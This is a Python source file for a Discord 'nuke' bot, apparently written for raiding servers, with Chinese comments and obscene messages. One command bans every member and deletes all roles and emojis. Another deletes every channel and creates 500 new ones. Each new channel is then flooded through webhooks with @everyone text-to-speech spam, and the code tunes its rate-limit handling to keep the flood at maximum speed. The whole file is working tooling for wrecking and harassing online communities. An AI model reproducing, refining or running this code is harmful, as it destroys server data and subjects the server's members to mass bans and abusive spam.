import asyncio
import random
import time

import aiohttp
import discord
from aiolimiter import AsyncLimiter
from discord.ext import commands

# == config ==
command_prefix = "!"
command_name = "nuke"
dall_name = "dall"

channel_name = "吃我雞巴"
webhook_name = "幹垃圾群組"
spam_msg = "@everyone @here\n吃我雞巴"

webhook_max_attempts = 20

bot_max_rps = 48            # bot 自身請求上限
webhook_max_rps = 0         # webhook 發送上限，0 = 完全不限
webhook_create_rps = 0      # webhook 建立節奏，0 = 只靠各自退避

# ============

bot = commands.Bot(command_prefix=command_prefix, intents=discord.Intents.all(), help_command=None)
token = ""

# ---- 分流限流：webhook 執行不吃 bot 的 48/s ----
bot_limiter = AsyncLimiter(max_rate=bot_max_rps, time_period=1)
webhook_limiter = AsyncLimiter(max_rate=webhook_max_rps, time_period=1) if webhook_max_rps else None
create_limiter = AsyncLimiter(max_rate=webhook_create_rps, time_period=1) if webhook_create_rps else None
_original_request = bot.http.request


def _is_webhook_exec(route):
    # /webhooks/{id}/{token} 才算；/channels/{id}/webhooks 是建立，走 bot_limiter
    return "/webhooks/" in (getattr(route, "path", "") or "")


async def rate_limited_request(*args, **kwargs):
    route = args[0] if args else kwargs.get("route")
    if _is_webhook_exec(route):
        if webhook_limiter is None:
            return await _original_request(*args, **kwargs)
        async with webhook_limiter:
            return await _original_request(*args, **kwargs)
    async with bot_limiter:
        return await _original_request(*args, **kwargs)


bot.http.request = rate_limited_request
# ------------------------------------------------

_tasks = set()


def _spawn(coro):
    """建立 task 並保留參照，避免被 GC 回收。"""
    task = asyncio.create_task(coro)
    _tasks.add(task)
    task.add_done_callback(_tasks.discard)
    return task


def _retry_after(e, default=5.0):
    """取出 429 的 Retry-After，加上抖動，只給自己用。"""
    try:
        wait = float(e.response.headers.get("Retry-After", default))
    except Exception:
        wait = default
    return wait + random.uniform(0.2, 0.6)


@bot.event
async def on_ready():
    print(f"您的炸群機器人 {bot.user} 已準備")
    print(f"清空成員/身分組/表情：{command_prefix}{dall_name}")
    print(f"頻道洗版：{command_prefix}{command_name}")


# ---- 刪除：先蒐集，再一次 gather ----

async def delete_channel(ctx):
    await asyncio.gather(
        *(c.delete() for c in list(ctx.guild.channels)),
        return_exceptions=True,
    )


async def delete_role(ctx):
    await asyncio.gather(
        *(r.delete() for r in ctx.guild.roles if not r.is_default()),
        return_exceptions=True,
    )


async def ban_member(ctx):
    await asyncio.gather(
        *(m.ban() for m in list(ctx.guild.members)),
        return_exceptions=True,
    )


async def delete_emoji(ctx):
    await asyncio.gather(
        *(e.delete() for e in list(ctx.guild.emojis)),
        return_exceptions=True,
    )


# ---- 建立 ----

async def create_channels(ctx):
    try:
        return await ctx.guild.create_text_channel(name=channel_name)
    except Exception as e:
        print(f"[建立頻道失敗] {e!r}")
        return None


async def extra(ctx):
    tasks = []
    for _ in range(500):
        tasks.append(asyncio.create_task(create_channels(ctx)))
    await asyncio.gather(*tasks, return_exceptions=True)


@bot.command(name=command_name)
async def nuke(ctx):
    await delete_channel(ctx)
    await asyncio.sleep(1)
    await extra(ctx)


@bot.command(name=dall_name)
async def dall(ctx):
    await asyncio.gather(
        delete_role(ctx),
        ban_member(ctx),
        delete_emoji(ctx),
    )


# ---- webhook 建立：無鎖，429 只影響自己 ----

async def create_webhook_with_retry(channel):
    attempts = 0

    while True:
        if channel.guild.get_channel(channel.id) is None:
            print(f"[跳過] {channel.name} 已被刪除")
            return None

        sleep_for = 0.0

        try:
            if create_limiter is not None:
                async with create_limiter:
                    wh = await channel.create_webhook(name=webhook_name)
            else:
                wh = await channel.create_webhook(name=webhook_name)

        except discord.RateLimited as e:
            sleep_for = _retry_after(e)
            print(f"[限流] {channel.name} 等 {sleep_for:.2f}s")

        except discord.Forbidden:
            print(f"[放棄] {channel.name} 沒有建立 webhook 的權限")
            return None

        except discord.NotFound:
            print(f"[跳過] {channel.name} 已消失")
            return None

        except discord.HTTPException as e:
            if e.status == 429:
                sleep_for = _retry_after(e)
                print(f"[限流] {channel.name} 等 {sleep_for:.2f}s")
            else:
                attempts += 1
                if attempts > webhook_max_attempts:
                    print(f"[放棄] {channel.name} 重試 {attempts} 次仍失敗：{e!r}")
                    return None
                print(f"[重試] {channel.name} {e!r}（第 {attempts} 次）")
                sleep_for = 1.0

        except (aiohttp.ClientError, asyncio.TimeoutError) as e:
            attempts += 1
            if attempts > webhook_max_attempts:
                print(f"[放棄] {channel.name} 重試 {attempts} 次仍失敗：{e!r}")
                return None
            print(f"[重試] {channel.name} {e!r}（第 {attempts} 次）")
            sleep_for = 1.0

        else:
            return wh

        await asyncio.sleep(sleep_for)


# ---- 洗版：每支 webhook 各自一條迴圈，誰慢誰卡自己 ----

async def spam(channel):
    webhooks = []
    cooldowns = {}              # webhook.id -> 冷卻結束時間（monotonic）
    state = {"stop": False}
    acquiring = 0

    async def acquire():
        nonlocal acquiring
        acquiring += 1
        try:
            wh = await create_webhook_with_retry(channel)
            if wh is not None and not state["stop"]:
                webhooks.append(wh)
                print(f"[加入] {channel.name} 的 webhook 已加入發送（共 {len(webhooks)} 支）")
                _spawn(webhook_loop(wh))
        finally:
            acquiring -= 1

    async def webhook_loop(wh):
        while True:
            if state["stop"]:
                return
            wait = cooldowns.get(wh.id, 0.0) - time.monotonic()
            if wait > 0:
                await asyncio.sleep(wait + random.uniform(0.02, 0.1))
                continue
            try:
                await wh.send(spam_msg, tts=True)
            except discord.NotFound:
                print(f"[移除] {channel.name} 的 webhook 失效，重新建立")
                if wh in webhooks:
                    webhooks.remove(wh)
                cooldowns.pop(wh.id, None)
                if acquiring == 0 and not state["stop"]:
                    _spawn(acquire())
                return
            except discord.Forbidden:
                print(f"[移除] {channel.name} 的 webhook 沒有權限")
                if wh in webhooks:
                    webhooks.remove(wh)
                cooldowns.pop(wh.id, None)
                return
            except discord.HTTPException as e:
                if e.status == 429:
                    wait = _retry_after(e)
                    cooldowns[wh.id] = time.monotonic() + wait
                    print(f"[限流] {channel.name} 的 webhook 冷卻 {wait:.2f}s")
                else:
                    cooldowns[wh.id] = time.monotonic() + 1.0
            except (aiohttp.ClientError, asyncio.TimeoutError):
                cooldowns[wh.id] = time.monotonic() + 1.0

    async def channel_loop():
        while True:
            if state["stop"]:
                return
            try:
                await channel.send(spam_msg, tts=True)
            except (discord.NotFound, discord.Forbidden) as e:
                print(f"[停止] {channel.name}：{e!r}")
                state["stop"] = True
                return
            except discord.HTTPException as e:
                if e.status == 429:
                    wait = _retry_after(e)
                    print(f"[限流] 頻道 {channel.name} 等 {wait:.2f}s")
                    await asyncio.sleep(wait)
                else:
                    await asyncio.sleep(1.0)
            except (aiohttp.ClientError, asyncio.TimeoutError):
                await asyncio.sleep(1.0)

    _spawn(channel_loop())
    _spawn(acquire())


@bot.event
async def on_guild_channel_create(channel):
    if not isinstance(channel, discord.TextChannel):
        return
    _spawn(spam(channel))


if __name__ == "__main__":
    bot.run(token)
